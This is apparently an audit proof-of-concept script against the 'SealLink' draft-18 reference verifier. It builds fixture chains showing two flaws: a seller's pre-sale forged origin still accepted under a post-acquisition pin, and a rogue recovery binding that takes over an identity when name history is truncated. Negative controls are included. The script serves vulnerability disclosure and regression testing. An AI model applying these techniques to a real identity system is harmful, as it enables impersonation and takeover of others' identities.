#!/usr/bin/env python3
"""
PoC 04 (BLOCKER B-04): Residual draft.17 H-02 & H-03 — Pre-Acquisition Seller
Impersonation of `trusted_origin_issuer_pins` AND `state3_locked_tail` Truncated-
History Adult Identity Hijack via Rogue 0x0c.

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def _kp(seed: str) -> dict[str, object]:
    sk_b = sl.sha256(seed.encode("utf-8"))
    sk = int.from_bytes(sk_b, "big") % (sl._N - 1) + 1
    pt = sl._point_mul(sl._G, sk)
    pub_c = bytes([2 + (pt[1] & 1)]) + pt[0].to_bytes(32, "big")
    return {"sk": sk_b, "comp": pub_c.hex(), "xonly": pub_c[1:].hex()}


def attack_4a_pre_acquisition_seller_impersonation() -> None:
    """
    seallink_verifier.py:4352-4354, 4730-4739, 3087-3107:
    `_is_trusted_origin_issuer` uses `_same_actor_reg` which ignores `owner_policy`.
    Seller S forges an origin under K_seller at h=749000, then sells id/reg-d11 to
    Authority A (K_auth) at h=749500. A verifier explicitly pinning A's post-acquisition
    `owner_policy = K_auth` STILL ADMITS S's pre-acquisition forged origin!
    """
    fx = bd11._build_autonomous_origin_rebind_fixture(
        "d18-b04a", recovery_mode="none", h_act=749744, tip_h=749800
    )
    ch = copy.deepcopy(fx["chain"])
    auth_kp = _kp("d18-b04a-auth-cold")
    auth_pol = {"kind": "key", "pk": auth_kp["comp"]}
    auth_cred = _kp("d18-b04a-auth-cred")

    reg_nrec = ch["names"]["id/reg-d11"]
    prev_u = reg_nrec["updates"][-1]
    u_xfer = _h32("d18-b04a-xfer")
    u_self = _h32("d18-b04a-self")
    auth_val = sl.jcs_encode({"link": {"cred": auth_cred["xonly"]}})
    reg_nrec["updates"].append(
        {
            "confirmed_height": 749500,
            "op": "NAME_UPDATE",
            "output_script_hex": sl.encode_name_output(
                "NAME_UPDATE", bytes.fromhex(rm._spk_hex(auth_pol)), name=b"id/reg-d11", value=auth_val
            ).hex(),
            "owner_policy": auth_pol,
            "prev_input": {
                "sighash_bytes": [1],
                "txid": prev_u["txid"],
                "vout": prev_u["vout"],
                "witness_policy": prev_u["owner_policy"],
            },
            "txid": u_xfer,
            "vout": 0,
        }
    )
    reg_nrec["updates"].append(
        {
            "confirmed_height": 749510,
            "op": "NAME_UPDATE",
            "output_script_hex": sl.encode_name_output(
                "NAME_UPDATE", bytes.fromhex(rm._spk_hex(auth_pol)), name=b"id/reg-d11", value=auth_val
            ).hex(),
            "owner_policy": auth_pol,
            "prev_input": {
                "sighash_bytes": [1],
                "txid": u_xfer,
                "vout": 0,
                "witness_policy": auth_pol,
            },
            "txid": u_self,
            "vout": 0,
        }
    )
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    auth_pin = {**fx["trusted_origin_issuer_pins"][0], "owner_policy": auth_pol}
    other_pin = {**auth_pin, "registration": {"txid": _h32("different-reg"), "vout": 0}}

    st_ctrl, err_ctrl = sv.Tier1Verifier(trusted_origin_issuer_pins=[other_pin]).verify_origin_and_status(
        fx["origin_bundle"], chv
    )
    st_exp, err_exp = sv.Tier1Verifier(trusted_origin_issuer_pins=[auth_pin]).verify_origin_and_status(
        fx["origin_bundle"], chv
    )

    print("[B-04 Part A - Pre-Acquisition Seller Impersonation of trusted_origin_issuer_pins]")
    print(f"  Control (different registration pin):       st={st_ctrl}, err={err_ctrl}")
    print(f"  EXPLOIT (pinned post-sale K_auth):          capacity={st_exp['capacity'] if st_exp else None}, err={err_exp}")

    assert st_ctrl is None and err_ctrl == "ORIGIN_UNVERIFIED"
    assert err_exp is None and st_exp is not None and st_exp["capacity"] == "autonomous"


def attack_4b_state3_locked_tail_adult_identity_hijack() -> None:
    """
    seallink_verifier.py:5687-5710:
    When active_reg has `history_truncated=True`, `state3_locked_tail` falls back to
    `eff_start_lock = pending_rec["h_start"]` when `first_error_height` is None (or allows
    `feh <= h_start` and `cap_confirmed_height is not None`), inspects the truncated history,
    concludes State-3 lockout, skips ORIGIN_STATUS_INCOMPLETE, and promotes rogue 0x0c!
    """
    fx = rm._build_base_origin_fixture()
    rec_seal_txid = fx["origin_bundle"]["origin"]["payload"]["name_recovery"]["recovery_seal"]["txid"]
    oid = fx["_origin_id"]
    b1 = fx["origin_bundle"]["name_binding"]
    rec_pol = fx["_rec_pol"]
    rec_own = _kp("d18-b04b-rogue")
    rec_own_pol = {"kind": "key", "pk": rec_own["comp"]}
    brec_reg = {"txid": _h32("d18-b04b-rogue-reg"), "vout": 0}

    ch = copy.deepcopy(fx["chain"])
    ch["names"]["id/child-leo-rogue"] = sv.make_name_history(
        "id/child-leo-rogue",
        brec_reg,
        rec_own_pol,
        {"link": {"origin": oid}},
        first_height=749100,
        update_height=749150,
        firstupdate_self_funded=True,
    )
    prev_r = ch["names"]["id/child-leo-rogue"]["updates"][-1]
    ch["names"]["id/child-leo-rogue"]["updates"].append(
        {
            "confirmed_height": 749400,
            "block_time": fx["_maj_unix"] + 1000,
            "op": "NAME_UPDATE",
            "output_script_hex": prev_r["output_script_hex"],
            "owner_policy": rec_own_pol,
            "prev_input": {
                "sighash_bytes": [1],
                "txid": prev_r["txid"],
                "vout": prev_r["vout"],
                "witness_policy": rec_own_pol,
            },
            "txid": _h32("d18-b04b-post-promo-self"),
            "vout": 0,
        }
    )
    b_rec = {
        "binding_mode": "recovery",
        "genesis": GENESIS_MAIN,
        "name": "id/child-leo-rogue",
        "network": "main",
        "next_recovery_policy": rec_pol,
        "next_recovery_vout": 0,
        "origin_id": oid,
        "owner_policy": rec_own_pol,
        "registration": brec_reg,
        "seq": 2,
        "supersedes_binding_id": sl.object_id(b1),
        "type": "seallink-name-binding/1",
    }
    t_rec = _h32("d18-b04b-trec")
    ch["txs"][rec_seal_txid]["outputs"]["0"]["spent_by_txid"] = t_rec
    ch["txs"][t_rec] = {
        "confirmed_height": 749200,
        "inputs": [rm.make_policy_input(rec_seal_txid, 0, rec_pol)],
        "opreturn_hex": sl.encode_opreturn(0x0C, sl.object_id(b_rec)).hex(),
        "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(rec_pol)}},
    }
    ch.setdefault("block_times", {})["749200"] = fx["_maj_unix"] + 100
    ch["block_times"]["749344"] = fx["_maj_unix"] + 500
    ch["block_times"]["749400"] = fx["_maj_unix"] + 1000
    ch["tip_header_time"] = fx["_maj_unix"] + 5000
    ch["tip_median_time_past"] = fx["_maj_unix"] + 4900
    ch["now"] = fx["_maj_unix"] + 5010
    ch["clock_watermark"] = fx["_maj_unix"] + 4000
    ch["credible_utc_interval"] = [fx["_maj_unix"] + 5000, fx["_maj_unix"] + 5020]

    ob = copy.deepcopy(fx["origin_bundle"])
    ob["recovery_bindings"] = [b_rec]
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"])

    # Negative control: BEFORE majority cutoff (ward still a minor), truncated active_reg properly fails ORIGIN_STATUS_INCOMPLETE!
    ch_ctrl = copy.deepcopy(ch)
    ch_ctrl["block_times"]["749200"] = fx["_maj_unix"] - 10000
    ch_ctrl["block_times"]["749344"] = fx["_maj_unix"] - 5000
    ch_ctrl["block_times"]["749400"] = fx["_maj_unix"] - 1000
    ch_ctrl["tip_header_time"] = fx["_maj_unix"] - 500
    ch_ctrl["tip_median_time_past"] = fx["_maj_unix"] - 600
    ch_ctrl["now"] = fx["_maj_unix"] - 400
    ch_ctrl["clock_watermark"] = fx["_maj_unix"] - 1000
    ch_ctrl["credible_utc_interval"] = [fx["_maj_unix"] - 500, fx["_maj_unix"] - 300]
    ch_ctrl["names"]["id/child-leo"]["history_truncated"] = True
    ch_ctrl["names"]["id/child-leo"].pop("first_error_height", None)
    rm.normalize_chain_fixture(ch_ctrl)
    st_ctrl, err_ctrl = v.verify_origin_and_status(ob, sv.ChainView(ch_ctrl))

    # EXPLOIT 4B-1: Post-majority truncated id/child-leo with first_error_height=None promotes rogue 0x0c!
    ch_none = copy.deepcopy(ch)
    ch_none["names"]["id/child-leo"]["history_truncated"] = True
    ch_none["names"]["id/child-leo"].pop("first_error_height", None)
    rm.normalize_chain_fixture(ch_none)
    st_none, err_none = v.verify_origin_and_status(ob, sv.ChainView(ch_none))

    # EXPLOIT 4B-2: Post-majority truncated id/child-leo with first_error_height=749100 <= h_start=749200 STILL promotes rogue 0x0c!
    ch_feh = copy.deepcopy(ch)
    ch_feh["names"]["id/child-leo"]["history_truncated"] = True
    ch_feh["names"]["id/child-leo"]["first_error_height"] = 749100
    rm.normalize_chain_fixture(ch_feh)
    st_feh, err_feh = v.verify_origin_and_status(ob, sv.ChainView(ch_feh))

    print("[B-04 Part B - state3_locked_tail Truncated-History Adult Identity Hijack]")
    print(f"  Control (pre-majority truncated):              st={st_ctrl}, err={err_ctrl}")
    print(f"  EXPLOIT 1 (truncated, first_error_height=None): active={st_none['effective_binding']['name'] if st_none else None}, err={err_none}")
    print(f"  EXPLOIT 2 (truncated, feh=749100 <= h_start):   active={st_feh['effective_binding']['name'] if st_feh else None}, err={err_feh}")

    assert st_ctrl is None and err_ctrl == "ORIGIN_STATUS_INCOMPLETE"
    assert err_none is None and st_none is not None and st_none["effective_binding"]["name"] == "id/child-leo-rogue"
    assert err_feh is None and st_feh is not None and st_feh["effective_binding"]["name"] == "id/child-leo-rogue"


if __name__ == "__main__":
    attack_4a_pre_acquisition_seller_impersonation()
    attack_4b_state3_locked_tail_adult_identity_hijack()
    print("POC_04_REPRODUCED_OK")
